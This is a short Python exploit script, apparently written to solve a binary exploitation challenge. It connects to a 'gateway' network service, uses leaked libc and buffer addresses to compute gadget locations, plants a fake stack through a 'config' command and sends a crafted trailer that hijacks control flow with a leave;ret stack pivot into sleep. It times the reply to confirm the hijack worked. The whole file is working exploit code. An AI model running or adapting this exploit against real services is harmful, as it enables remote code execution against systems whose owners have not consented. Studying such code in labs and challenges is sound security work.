import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_pivot_sleep():
    host, port = get_target()
    s = socket.socket()
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    leave_ret = libc_base + 0x4da83
    sleep_addr = libc_base + 0xea570

    fake_rbp = blob_addr + 0x100
    blob_data = bytearray(512)
    # fake stack at 0x100:
    # 0x100: dummy rbp
    # 0x108: sleep_addr
    blob_data[0x100:0x108] = p64(0)
    blob_data[0x108:0x110] = p64(sleep_addr)

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'test\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    t0 = time.time()
    try:
        s.settimeout(2.0)
        res = s.recv(1024)
        print(f"Closed after {time.time()-t0:.3f}s, recv: {repr(res)}")
    except socket.timeout:
        print(f"[!] TIMEOUT! It is sleeping! The pivot WORKED!")
    s.close()

if __name__ == '__main__':
    test_pivot_sleep()
